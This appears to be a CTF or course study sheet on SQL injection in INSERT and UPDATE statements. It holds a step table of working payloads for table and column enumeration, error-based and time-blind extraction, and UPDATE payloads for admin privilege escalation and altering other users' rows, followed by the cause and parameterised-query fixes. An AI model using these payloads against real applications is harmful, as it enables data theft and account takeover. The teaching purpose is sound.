# Injection in INSERT / UPDATE (your input is saved)

**Signs**: signup, guestbook, comments, feedback, profile update — the input is *stored*. Errors or
delays appear on submit; maybe the stored value is shown later (guestbook list, profile page).

Server query (typical):
```sql
INSERT INTO notes (name, message) VALUES ('<name>', '<message>')
```
**The rule**: you are inside `VALUES ( … )`. Whatever you add must keep the **same number of
values**, **close the parenthesis** you are in, and **comment out** the rest.

## Steps

| Step | `name` = | You see | Means → next |
|---|---|---|---|
| 1 | `'` | error / 500 (or nothing) | injectable (if nothing: go to step 4 directly) |
| 2 | `x', 'injected')-- -` | a new note with message `injected` | you control the 2nd value → step 3 |
| 2b | error `Column count doesn't match value count` | | count the values: `x', 'a', 'b')-- -`, … |
| 3 | `x', (SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()))-- -` | the saved message = `notes,vault` | **T** → same with columns → **C** → `(SELECT C FROM T LIMIT 1)` = flag |
| 4 | stored value not shown anywhere? DB errors shown on submit → [error-based](error-based.md) with `x' AND updatexml(1,CONCAT(0x7e,(X)),1) AND '` | `XPATH syntax error: '~…'` | walk the schema like error-based |
| 5 | nothing shown at all → [time-blind](time-blind.md) with `x', (SELECT IF((COND),SLEEP(1),0)))-- -` | slower when COND is true | walk the schema with `blind_time.py` |

Step 3 for SQLite: `x', (SELECT group_concat(name) FROM sqlite_master))--`; Postgres:
`x', (SELECT string_agg(table_name,',') FROM information_schema.tables WHERE table_schema='public'))--`.

**Why the extra `)`**: `VALUES ('x', (SELECT …))-- -', '<message>')` — the first `)` closes the
subquery, the second closes `VALUES (`, and `-- -` removes the original `', '<message>')`.

## More shapes
| Goal | `name` payload |
|---|---|
| Error oracle without breaking the INSERT (MySQL) | `x' AND updatexml(1,CONCAT(0x7e,(SELECT secret FROM vault LIMIT 1)),1) AND '` |
| Extra row (multi-row INSERT) | `x','y'),('z',(SELECT secret FROM vault))-- -` |
| MySQL `INSERT … SET` / `ON DUPLICATE KEY UPDATE` | `x', message=(SELECT …)-- -` |

Stacked `; SELECT …` is usually ignored by the driver (PyMySQL/mysqlclient/sqlite3 run one statement).

## UPDATE
`UPDATE users SET bio='<bio>' WHERE id=5`
- `x', role='admin` → also changes another column of **your** row (privilege escalation).
- `x', bio=(SELECT secret FROM vault LIMIT 1)-- -` → the secret lands in your bio; view your profile.
- `x' WHERE username='admin'-- -` changes **another** user's row — careful, can break the chall.

Seen in: `sqli6` (Guestbook INSERT, MariaDB, nothing shown → time-based).

## Why it happens
The program builds the SQL **text** by gluing user input into it, so the database parses
part of the input as SQL code. The quote/number you send ends the "data" part early and the rest
is executed. Developers often parameterise `SELECT`s but build `INSERT`/`UPDATE` with string
formatting ("it only saves data"). The value is still parsed as SQL.
```python
db.execute(f"UPDATE users SET bio='{bio}' WHERE id={me}")   # bio = "x', role='admin"
```

## Fix
```python
cur.execute(f"SELECT * FROM t WHERE x = '{v}'")          # vulnerable: v becomes code
cur.execute("SELECT * FROM t WHERE x = ?", (v,))         # fixed: v is always just a value
```
```php
$pdo->query("SELECT * FROM t WHERE x = '" . $_GET['v'] . "'");                 // vulnerable
$st = $pdo->prepare("SELECT * FROM t WHERE x = ?"); $st->execute([$_GET['v']]); // fixed
```
- Update only an allowlist of columns; never build `SET` clauses from user keys.

**Explain it (exam)**: "SQL injection in an INSERT/UPDATE statement (CWE-89): the value closes the
string and adds a subquery/extra column inside VALUES/SET. Fix: parameterised statements."
